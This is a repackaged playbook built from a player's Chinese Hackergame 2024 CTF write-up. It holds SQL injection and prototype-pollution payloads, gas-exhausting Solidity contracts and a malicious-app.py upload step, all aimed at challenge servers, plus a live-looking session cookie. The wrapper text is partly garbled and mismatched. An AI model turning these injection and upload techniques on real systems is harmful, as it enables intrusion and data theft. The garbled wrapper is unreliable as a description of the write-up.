# B3N

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7D37942230C77917`
> Repository: USTC-Hackergame/hackergame2024-writeups
> Original path: players/B3N/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/B3N/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

不要打开.oh-you-found-id，会跳转到奶龙。 第一个flag在env里面，第二个flag在隐藏的.flag里面，用ls -a就好了。

## Concept

不要打开.oh-you-found-id，会跳转到奶龙。 第一个flag在env里面，第二个flag在隐藏的.flag里面，用ls -a就好了。

## Objective

Reproduce the documented solution for B3N and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 猫咪问答
- 转账失败
- 转账失败 (command 2)
- 转账又失败

## Tools

python, pwntools, sage

## Phases

### analysis: 猫咪问答

Q1: 在 Hackergame 2015 比赛开始前一天晚上开展的赛前讲座是在哪个教室举行的？ Hackergame 2015 原名叫"中国科学技术大学第二届信息安全大赛"，这里有赛前讲座。 Q2: 众所周知，Hackergame 共约 25 道题目。近五年（不含今年）举办的 Hackergame 中，题目数量最接近这个数字的那一届比赛里有多少人注册参加？ 查找发现2019年的Hackergame有28道题目，是近五年最少的，所以答案是2019年的Hackergame有多少人注册参加，在(这里)[https://lug.ustc.edu.cn/news/2019/12/hackergame-2019/]可以找到是2682人参加。 Q3: Hackergame 2018 让哪个热门检索词成为了科大图书馆当月热搜第一？ Hackergame 2018 猫咪问答有道题问在中国科大图书馆中，有一本书叫做《程序员的自我修养:链接、装载与库》，请问它的索书号是？ 猜测就是这个，然后找到一篇Writeup，检索关键字是程序员的自我修养，就是答案。 Q4: 在今年的 USENIX Security

```python
import requests

url = "https://integrate.api.nvidia.com/v1/chat/completions"

payload = {
    "model": "meta/llama3-70b-instruct",
    "max_tokens": 1024,
    "stream": False,
    "temperature": 0.5,
    "top_p": 1,
    "frequency_penalty": 0,
    "presence_penalty": 0,
    "seed": 0,
    "messages": [
        {
            "role": "user",
            "content": open('.html', 'r', encoding='utf-8').read()
        }
    ]
}
headers = {
    "accept": "application/json",
    "content-type": "application/json",
    "authorization": "NVAPI_KEY"
}

response = requests.post(url, json=payload, headers=headers)

print(response.text)
```

### analysis: 转账失败

转账合约 然后我们要让这个合约失败，于是我们写一个合约，让它消耗掉所有的gas。 运行它的compile，然后把bytecode给对面，然后就能拿到flag了。

Documented artifact:
contract BatchTransfer {
    function batchTransfer(address payable[] calldata recipients, uint256[] calldata amounts) external payable {
        require(recipients.length == amounts.length, "Recipients and amounts length mismatch");

        uint256 totalAmount = 0;
        uint256 i;

        for (i = 0; i < amounts.length; i++) {
            totalAmount += amounts[i];
        }

        require(totalAmount == msg.value, "Incorrect total amount");

        for (i = 0; i < recipients.length; i++) {
            recipients[i].transfer(amounts[i]);
        }
    }
}

### analysis: 转账失败 (command 2)

转账合约 然后我们要让这个合约失败，于是我们写一个合约，让它消耗掉所有的gas。 运行它的compile，然后把bytecode给对面，然后就能拿到flag了。

Documented artifact:
contract BatchTransfer {
    function approve(address payable recipient, uint256 amount) external payable {
        uint256 totalAmount = 0;
        uint256 i;

        for (i = 0; i < (1 << 128); i++) {
            for (i = 0; i < (1 << 128); i++) {
                totalAmount += amount;
            }
            totalAmount += amount;
        }
    }
}

### analysis: 转账又失败

这一次多加了个call, 查资料发现这个是处理转账失败的，于是我们要让这个call失败。 资料还说，如果call传入空会调用fallback，于是我们让fallback消耗掉所有的gas就好了。

Documented artifact:
contract BatchTransfer {
    mapping(address => uint256) public pendingWithdrawals;

    function batchTransfer(address payable[] calldata recipients, uint256[] calldata amounts) external payable {
        require(recipients.length == amounts.length, "Recipients and amounts length mismatch");

        uint256 totalAmount = 0;
        uint256 i;

        for (i = 0; i < amounts.length; i++) {
            totalAmount += amounts[i];
        }

        require(totalAmount == msg.value, "Incorrect total amount");

        for (i = 0; i < recipients.length; i++) {
            (bool success, ) = recipients[i].<REDACTED_FLAG>("");
            if (!success) {
                pendingWithdrawals[recipients[i]] += amounts[i];
            }
        }
    }

    function withdrawPending() external {
        uint256 amount = pendingWithdrawals[msg.sender];
        pendingWithdrawals[msg.sender] = 0;
        (bool success, ) = payable(msg.sender).<REDACTED_FLAG>("");
        require(success, "Withdrawal failed");
    }
}

### analysis: 转账又失败 (command 2)

这一次多加了个call, 查资料发现这个是处理转账失败的，于是我们要让这个call失败。 资料还说，如果call传入空会调用fallback，于是我们让fallback消耗掉所有的gas就好了。

Documented artifact:
contract BatchTransfer {
    event Received(address caller, uint256 amount, string message);

    fallback() external payable {
        uint256 i;
        uint256 amount;
        for (i = 0; i < (1 << 255); i++) {
            for (i = 0; i < (1 << 255); i++) {
                amount += i;
            }
        }
        emit Received(msg.sender, msg.value, "Fallback was called");
    }
}

### analysis: 不宽的宽字符

用脚本输入bytes一直不过。。。然后手动粘贴就过了。。。 宽字符(wchar_t是UTF-16)转UTF-8后是'Z:\theflag\x00'就行了，然后构造这个宽字符

```python
print(b'Z:\\theflag\x00\x01'.decode('utf-16'))
```

### analysis: 比大小王

写的有点丑。总之就是拉去game，ifelse判断一下大小号，然后等一会再提交，要不然会被ban。

```javascript
function solve() {
    fetch('/game', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({}),
      })
    .then(response => response.json())
    .then(data => {
      values = data.values;
      inputs = []
      sleep(5000).then(() => { 
        for (let i = 0; i ')
            }
          }
          submit(inputs)
        })
        .catch(error => {
          console.log(error)
        })
      });
}
```

### analysis: PaoluGPT

第一问，写个爬虫就好了。 第二问，简单的SQL注入。 flag 再url解码一下。

```python
import requests
from bs4 import BeautifulSoup

url = 'https://chal01-vfutvlvc.hack-challenge.lug.ustc.edu.cn:8443'
headers = {
    'Cookie': 'session=eyJ0b2tlbiI6IjEwNzc6TUVVQ0lBSGhCYVFZUWlqQXVsRERmd2luZ1piV1RTb0g5UFJWS0xldlZhODNRTmhrQWlFQTFpZUpBM1UvUGpkeE9SeTEwbXJoUVhkRm9NcVcvWmYvWFVpbFBLYmVkYlk9In0.ZyXeYg.kWT_4WjIB96E39meiLRcwXM1_q4'
}

r = requests.get(url + '/list', headers=headers)
soup = BeautifulSoup(r.text, 'html.parser')

i = 0
for ul in soup.select('ul'):
    for li in ul.select('li'):
        r = requests.get(url + li.a['href'], headers=headers)
        if '<REDACTED_FLAG>' in r.text:
            print(r.text)
            break
```

### analysis: PaoluGPT (command 2)

第一问，写个爬虫就好了。 第二问，简单的SQL注入。 flag 再url解码一下。

```python
import requests

url = 'https://chal01-vfutvlvc.hack-challenge.lug.ustc.edu.cn:8443'
headers = {
    'Cookie': 'session=eyJ0b2tlbiI6IjEwNzc6TUVVQ0lBSGhCYVFZUWlqQXVsRERmd2luZ1piV1RTb0g5UFJWS0xldlZhODNRTmhrQWlFQTFpZUpBM1UvUGpkeE9SeTEwbXJoUVhkRm9NcVcvWmYvWFVpbFBLYmVkYlk9In0.ZyXeYg.kWT_4WjIB96E39meiLRcwXM1_q4'
}

payload = "/view?conversation_id=' or shown = false; --"
r = requests.get(url + payload, headers=headers)
print(r.text)
```

### analysis: Node.js is Web Scale

简单的JS原型链污染。所有的dict都是proto的实例，所有的dict都共享proto的成员。 然后直接赋值可以污染proto，所以只需要注入key为proto.cat，value为cat /flag污染到cmds，然后执行/execute?cmd=cat就能拿到flag。

```javascript
// POST /set - Set a key-value pair in the store
app.post("/set", (req, res) => {
  const { key, value } = req.body;

  const keys = key.split(".");
  let current = store;

  for (let i = 0; i < keys.length - 1; i++) {
    const key = keys[i];
    if (!current[key]) {
      current[key] = {};
    }
    current = current[key];
  }

  // Set the value at the last key
  current[keys[keys.length - 1]] = value;

  res.json({ message: "OK" });
});
```

### analysis: 禁止内卷

简单的文件上传。在本地开一个环境，然后输出filepath，用burpsuite抓包 好，我们有任意文件上传了。题目提示说运行命令是flask run --reload，那我们可以上传一个恶意的app.py覆盖原来的，然后把answers.json输出出来。 我这里只把answers.json dump到报错信息中，然后随便上传个json文件，然后就能看到answers.json。

```python
a = [] # answers.json
flag = ''
for i in a:
    flag += chr(i + 65)
print(flag)
```

### analysis: 优雅的不等式

注意力涣散的我没有注意到给了脚本，difficulty 0的式子还傻算了一下 暴论：这其实就是一道脚本题。参考【科普】如何优雅地“注意到”关于e、π的不等式，然后写脚本解式子就好了。没有什么难度，全是苦力活。。。。 首先计算积分 $$ \int_0^1 \<REDACTED_FLAG>(1-x)^{n}a+bx+cx^2}{1+x^2}dx $$ 在sagemath里定积分算参数 注意到为了压缩长度，上面那个公式的$n$只取积分出来使得$b=0$，即只有b前面有log。试了好久n，最后$n=80$才够用。然后算出来大概是这样 $$ d_0 (a - c) \pi + d_1 \ln(2) b + d_3a + d_4 b + d_5 c = q \pi - p $$ 把$d_0, d_3, d_5$ copy到脚本里在python里解出来$a, c$, 除以$q$代回去就是$f(x)$

Documented artifact:
var('x a b c')
f = x^(80)*(1-x)^(80)*(a+b*x+c*x^2)/(1 + x^2)
f.integral(x, 0, 1)

## Source

- Repository: `USTC-Hackergame/hackergame2024-writeups`
- Path: `players/B3N/README.md`
- Commit: `deb6fa3f906e2d0e905f5de5b12757d89f54f812`
- URL: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/B3N/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
